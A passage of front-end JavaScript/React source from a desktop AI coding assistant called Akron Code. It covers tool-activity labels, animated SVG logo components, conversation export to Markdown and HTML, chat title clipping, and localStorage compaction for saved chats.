        return { verb: 'REA · ' + nStr.replace(/^mcp__rea__/, ''), target: shortPath(a.path || a.binary_path || a.target || a.query || ''), icon: 'Orbit' };
      }
      const file = base(a.path || a.file_path || a.TargetFile || a.AbsolutePath || '');
      if (!nStr) return { verb: 'Working', target: file, icon: 'Wrench' };
      const parts = nStr.replace(/^mcp__akron__/, '').replace(/^mcp__/, '').split('__'); const inner = parts.pop(); const own = TOOL_WORDS[inner.toLowerCase()];
      if (own) return { verb: own[0], target: file, icon: /^browser_|^verify_ui$/.test(inner) ? 'Globe' : 'Wrench' };
      const words = inner.replace(/([a-z])([A-Z])/g, '$1 $2').replace(/[_-]+/g, ' ').trim().toLowerCase();
      return { verb: 'Using', target: [parts.join(' ').replace(/[_-]+/g, ' ').trim(), words, file].filter(Boolean).join(' · ').slice(0, 90), icon: 'Wrench' };
    }
  }
}

// One-line "what the agent is doing right now" banner above the reply.

export function timeGreeting() {
  const h = new Date().getHours();
  if (h < 5) return 'Good evening';
  if (h < 12) return 'Good morning';
  if (h < 18) return 'Good afternoon';
  return 'Good evening';
}

// Akron Code brand mark — emerald symbiote sunburst (user-supplied artwork,
// build/logo-mark.svg). Below ~30 px the full 12-ray mark plus its orbiting
// tendrils collapses into mush, so small surfaces (titlebar, avatars, list
// rows) get a compact 8-ray cut that keeps the same silhouette.
export const MARK = '#10B981';
export const MARK_GLOW = '#A7F3D0';
export const COMPACT_RAYS = [0, 45, 90, 135, 180, 225, 270, 315];

export function CompactMark({ size, active }) {
  return (
    <svg className={'logo' + (active ? ' logo-live' : '')} width={size} height={size} viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg" role="img" aria-label="Akron Code">
      <g fill={MARK} className="logo-rays">
        <circle cx="50" cy="50" r="17" className="logo-core" />
        {COMPACT_RAYS.map((deg) => (
          <rect key={deg} x="43.5" y="5" width="13" height="31" rx="6.5" transform={`rotate(${deg} 50 50)`} />
        ))}
      </g>
      <circle className="logo-core" cx="50" cy="50" r="7.5" fill={MARK_GLOW} opacity="0.55" />
    </svg>
  );
}

// Full mark: 12 radial rays in two counter-breathing groups, a pulsing core and
// six orbiting tendril circles, all through a gooey filter (the "symbiote"
// look). Animation is CSS/SMIL inside the SVG and honours reduced-motion.
// Item 46r: it moves only while the agent works (`active`) or the pointer is on it. The welcome
// screen showed it in motion all the time: a blur filter redrawn for every frame of about 20 animations
// kept an idle window busy. At rest it is the same mark, still; the SMIL parts are not rendered.
export function FullMark({ size, active }) {
  const [hover, setHover] = useState(false);
  let reduce = false;
  try { reduce = Boolean(typeof window !== 'undefined' && window.matchMedia && window.matchMedia('(prefers-reduced-motion: reduce)').matches); } catch (_) {}
  const live = !reduce && Boolean(active || hover);
  const anim = (attributeName, values, dur) => (live ? <animate attributeName={attributeName} values={values} dur={dur} repeatCount="indefinite" /> : null);
  const raysA = [
    [191, 76, 18, 96, 9, 0], [192, 88, 16, 84, 8, 32], [190, 72, 20, 102, 10, 64],
    [192, 92, 16, 80, 8, 95], [191, 74, 18, 98, 9, 128], [192, 86, 16, 86, 8, 158],
  ];
  const raysB = [
    [190, 75, 20, 98, 10, 188], [192, 90, 16, 82, 8, 218], [191, 70, 18, 104, 9, 248],
    [192, 88, 16, 84, 8, 278], [190, 76, 20, 96, 10, 306], [192, 92, 16, 80, 8, 334],
  ];
  const glowSpokes = [[0, 96, 58], [64, 94, 62], [128, 96, 58], [188, 94, 62], [248, 92, 64], [306, 96, 58]];
  return (
    <svg className={'logo' + (active ? ' logo-live' : '') + (live ? ' ak-anim' : '')} width={size} height={size} viewBox="0 0 400 400" xmlns="http://www.w3.org/2000/svg" role="img" aria-label="Akron Code" onMouseEnter={() => setHover(true)} onMouseLeave={() => setHover(false)}>
      <defs>
        <filter id="akGooMark" x="-30%" y="-30%" width="160%" height="160%">
          <feGaussianBlur in="SourceGraphic" stdDeviation="7" result="blur" />
          <feColorMatrix in="blur" values="1 0 0 0 0  0 1 0 0 0  0 0 1 0 0  0 0 0 22 -9" result="goo" />
          <feComposite in="SourceGraphic" in2="goo" operator="atop" />
        </filter>
        <style>{`
          .ak-core-spin { transform-origin: 200px 200px; }
          .ak-anim .ak-core-spin { animation: akSlowPulseSpin 12s ease-in-out infinite; }
          .ak-orbit-1 { transform-origin: 200px 200px; }
          .ak-anim .ak-orbit-1 { animation: akOrbitCw 7s linear infinite; }
          .ak-orbit-2 { transform-origin: 200px 200px; }
          .ak-anim .ak-orbit-2 { animation: akOrbitCcw 9s linear infinite; }
          .ak-ray-a { transform-origin: 200px 200px; }
          .ak-anim .ak-ray-a { animation: akBreathe 3.2s ease-in-out infinite alternate; }
          .ak-ray-b { transform-origin: 200px 200px; }
          .ak-anim .ak-ray-b { animation: akBreathe 2.6s ease-in-out infinite alternate-reverse; }
          @keyframes akSlowPulseSpin { 0% { transform: rotate(0deg) scale(0.97); } 50% { transform: rotate(180deg) scale(1.04); } 100% { transform: rotate(360deg) scale(0.97); } }
          @keyframes akOrbitCw { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
          @keyframes akOrbitCcw { 0% { transform: rotate(360deg); } 100% { transform: rotate(0deg); } }
          @keyframes akBreathe { 0% { transform: scale(0.92); } 100% { transform: scale(1.09); } }
          @media (prefers-reduced-motion: reduce) { .ak-anim .ak-core-spin, .ak-anim .ak-orbit-1, .ak-anim .ak-orbit-2, .ak-anim .ak-ray-a, .ak-anim .ak-ray-b { animation: none; } }
        `}</style>
      </defs>
      <g filter="url(#akGooMark)">
        <g fill={MARK}>
          <circle cx="200" cy="200" r="34">
            {anim('r', '30;38;29;35;30', '3.5s')}
          </circle>
          <g className="ak-core-spin">
            <g className="ak-ray-a">
              {raysA.map(([x, y, w, h, rx, deg]) => (
                <rect key={deg} x={x} y={y} width={w} height={h} rx={rx} transform={`rotate(${deg} 200 200)`} />
              ))}
            </g>
            <g className="ak-ray-b">
              {raysB.map(([x, y, w, h, rx, deg]) => (
                <rect key={deg} x={x} y={y} width={w} height={h} rx={rx} transform={`rotate(${deg} 200 200)`} />
              ))}
            </g>
          </g>
          <g className="ak-orbit-1">
            <circle cx="200" cy="84" r="13">
              {anim('cy', '84;62;92;74;84', '2.8s')}
              {anim('r', '13;8;15;10;13', '2.8s')}
            </circle>
            <circle cx="304" cy="245" r="12">
              {anim('cx', '304;326;294;316;304', '3.4s')}
              {anim('r', '12;7;14;9;12', '3.4s')}
            </circle>
            <circle cx="102" cy="252" r="11">
              {anim('cx', '102;78;112;88;102', '3.1s')}
              {anim('r', '11;6;13;8;11', '3.1s')}
            </circle>
          </g>
          <g className="ak-orbit-2">
            <circle cx="278" cy="112" r="10">
              {anim('cy', '112;88;122;98;112', '2.5s')}
              {anim('r', '10;5;12;7;10', '2.5s')}
            </circle>
            <circle cx="118" cy="118" r="12">
              {anim('cy', '118;92;128;104;118', '3.6s')}
              {anim('r', '12;7;14;9;12', '3.6s')}
            </circle>
            <circle cx="200" cy="316" r="13">
              {anim('cy', '316;342;306;330;316', '2.9s')}
              {anim('r', '13;7;15;9;13', '2.9s')}
            </circle>
          </g>
        </g>
      </g>
      <g className="ak-core-spin" opacity="0.55" fill={MARK_GLOW}>
        <circle cx="200" cy="200" r="14">
          {anim('r', '12;17;11;15;12', '3.5s')}
        </circle>
        {glowSpokes.map(([deg, y, h]) => (
          <rect key={deg} x="197" y={y} width="6" height={h} rx="3" transform={`rotate(${deg} 200 200)`} />
        ))}
      </g>
    </svg>
  );
}

export function Logo({ size = 20, active = false }) {
  return size < 30 ? <CompactMark size={size} active={active} /> : <FullMark size={size} active={active} />;
}

// ---------- Conversation export / share ----------
// Claude Desktop's "Share chat" publishes a public link; Akron Code has no backend, so
// the local equivalent is a self-contained HTML share file (open in any browser, no
// server) plus Markdown/JSON export. All three route through the renderer and land in
// a native save dialog via `autobot:saveFile`.
// Hunt 45: a non-numeric or out-of-range ts must not make export throw (RangeError: Invalid time value).
function exportIso(ts) {
  const d = new Date(ts || Date.now());
  return Number.isFinite(d.getTime()) ? d.toISOString() : new Date().toISOString();
}

export function convToMarkdown(conv) {
  const title = String(conv.title || '').replace(/\s+/g, ' ').trim() || 'Untitled conversation';
  const lines = ['# ' + title, ''];
  const ts = exportIso(conv.ts);
  lines.push('> Exported from Akron Code — ' + ts, '');
  for (const m of conv.messages || []) {
    const who = m.role === 'user' ? '**You**' : '**Akron Code**';
    lines.push('## ' + who, '');
    if (m.content) lines.push(m.content, '');
    for (const a of m.attachments || []) {
      if (a.isImage && a.dataUrl) lines.push('![image](' + a.dataUrl + ')', '');
      else lines.push('📎 ' + (a.name || 'file') + (a.size ? ' (' + fmtSize(a.size) + ')' : ''), '');
    }
    lines.push('');
  }
  return lines.join('\n');
}

export function convToHtml(conv) {
  const title = escapeHtml(conv.title || 'Untitled conversation');
  const ts = exportIso(conv.ts);
  const body = (conv.messages || []).map((m) => {
    const role = m.role === 'user' ? 'You' : 'Akron Code';
    let html = '<div class="msg ' + m.role + '"><div class="role">' + role + '</div>';
    if (m.content) html += '<div class="content">' + renderMarkdown(m.content) + '</div>';
    for (const a of m.attachments || []) {
      if (a.isImage && a.dataUrl) html += '<img class="att" src="' + escapeHtml(a.dataUrl) + '" alt="' + escapeHtml(a.name || '') + '"/>';
      else html += '<div class="att">📎 ' + escapeHtml(a.name || 'file') + (a.size ? ' (' + fmtSize(a.size) + ')' : '') + '</div>';
    }
    return html + '</div>';
  }).join('\n');
  return `<!doctype html>
<html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="default-src 'none'; img-src data:; style-src 'unsafe-inline'"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>${title}</title>
<style>
body{font-family:-apple-system,BlinkMacSystemFont,Segoe UI,Roboto,sans-serif;max-width:820px;margin:0 auto;padding:32px 20px;background:#f7f7f5;color:#1a1a1a;line-height:1.6}
h1{font-size:22px;margin:0 0 4px} .meta{color:#888;font-size:12px;margin-bottom:24px}
.msg{background:#fff;border:1px solid #e5e5e0;border-radius:10px;padding:14px 16px;margin:12px 0}
.msg.assistant{background:#fbfbf9} .role{font-weight:600;font-size:12px;text-transform:uppercase;letter-spacing:.05em;color:#059669;margin-bottom:8px}
.msg.user .role{color:#0b5fff} .content pre{background:#f0f0ee;padding:12px;border-radius:8px;overflow:auto}
.content img{max-width:100%} .att{color:#666;font-size:13px;margin-top:6px} img.att{max-width:100%;border-radius:8px;margin-top:8px}
</style></head><body><h1>${title}</h1><div class="meta">Exported from Akron Code — ${ts}</div>${body}</body></html>`;
}

// ---------- Environment panel (the ··· pane) ----------
// Example's right-hand pane answers three questions in one place: which machine
// and folder the agent is working in, how much of the context window is spent,
// and which connectors are attached. It is a view over state that already
// exists — nothing here invents a number.

// Chat titles from the first message: one line, cut at a word boundary with an
// ellipsis ("...creates swarm_a.txt cont" read like a typo).
export function clipTitle(text, max = 48) {
  const one = String(text || '').replace(/\s+/g, ' ').trim();
  if (one.length <= max) return one;
  const cut = one.slice(0, max).replace(/[\uD800-\uDBFF]$/, ''); // never half an emoji
  const sp = cut.lastIndexOf(' ');
  return (sp >= max * 0.6 ? cut.slice(0, sp) : cut).replace(/[\s,.;:!?-]+$/, '') + '…';
}

// Chats are one localStorage entry; screenshots and pasted files inside it can
// push it past the storage quota, after which every save failed SILENTLY and a
// reload went back to the last snapshot that fit. Save in full when possible,
// otherwise save a copy with the bulky payloads of older messages trimmed, and
// report what happened so the UI can say so.
const BIG_FIELD = 48 * 1024;
const BIG_TOOL_RESULT = 8 * 1024;
export function compactConvsForStorage(convs, { keepRecent = 6 } = {}) {
  const trimStr = (s, n) => (typeof s === 'string' && s.length > n ? s.slice(0, n) + '\n…[trimmed to keep chats saving]' : s);
  return (Array.isArray(convs) ? convs : []).map((c) => {
    if (!c || !Array.isArray(c.messages)) return c;
    const n = c.messages.length;
    const messages = c.messages.map((m, i) => {
      if (!m || i >= n - keepRecent) return m;
      const out = { ...m };
      if (Array.isArray(m.attachments)) {
        out.attachments = m.attachments.map((a) => {
          if (!a) return a;
          const big = (typeof a.dataUrl === 'string' && a.dataUrl.length > BIG_FIELD) || (typeof a.content === 'string' && a.content.length > BIG_FIELD);
          return big ? { name: a.name, size: a.size, isImage: a.isImage, isText: a.isText, trimmed: true } : a;
        });
      }
      if (Array.isArray(m.tools)) out.tools = m.tools.map((t) => (t && typeof t.result === 'string' && t.result.length > BIG_TOOL_RESULT ? { ...t, result: trimStr(t.result, BIG_TOOL_RESULT) } : t));
      return out;
    });
    const archived = Array.isArray(c.archivedMessages) && c.archivedMessages.length > 100 ? c.archivedMessages.slice(-100) : c.archivedMessages;
    return { ...c, messages, ...(archived !== c.archivedMessages ? { archivedMessages: archived } : {}) };
  });
}

export function saveConvsJSON(key, convs, opts = {}) {
  try { localStorage.setItem(key, JSON.stringify(convs)); return { ok: true }; } catch (_) {}
  try { localStorage.setItem(key, JSON.stringify(compactConvsForStorage(convs))); return { ok: true, compacted: true }; } catch (_) {}
  try { localStorage.setItem(key, JSON.stringify(compactConvsForStorage(convs, { keepRecent: 1 }))); return { ok: true, compacted: true }; } catch (_) {}
  // Still too big: older chats that Akron's database holds are kept here as stubs and load from the
  // database when opened (src/utils/convStore.js). Never a chat the database has not confirmed.
  if (opts.confirmed && opts.confirmed.size) {
    for (const keepFull of [30, 10, 3]) {
      try {
        const slim = slimConvsForStorage(compactConvsForStorage(convs, { keepRecent: 1 }), { keepFull, confirmed: opts.confirmed, keepId: opts.keepId || '' });
        localStorage.setItem(key, JSON.stringify(slim));
        return { ok: true, compacted: true, slimmed: true };
      } catch (_) {}
    }
  }
  return { ok: false };
}
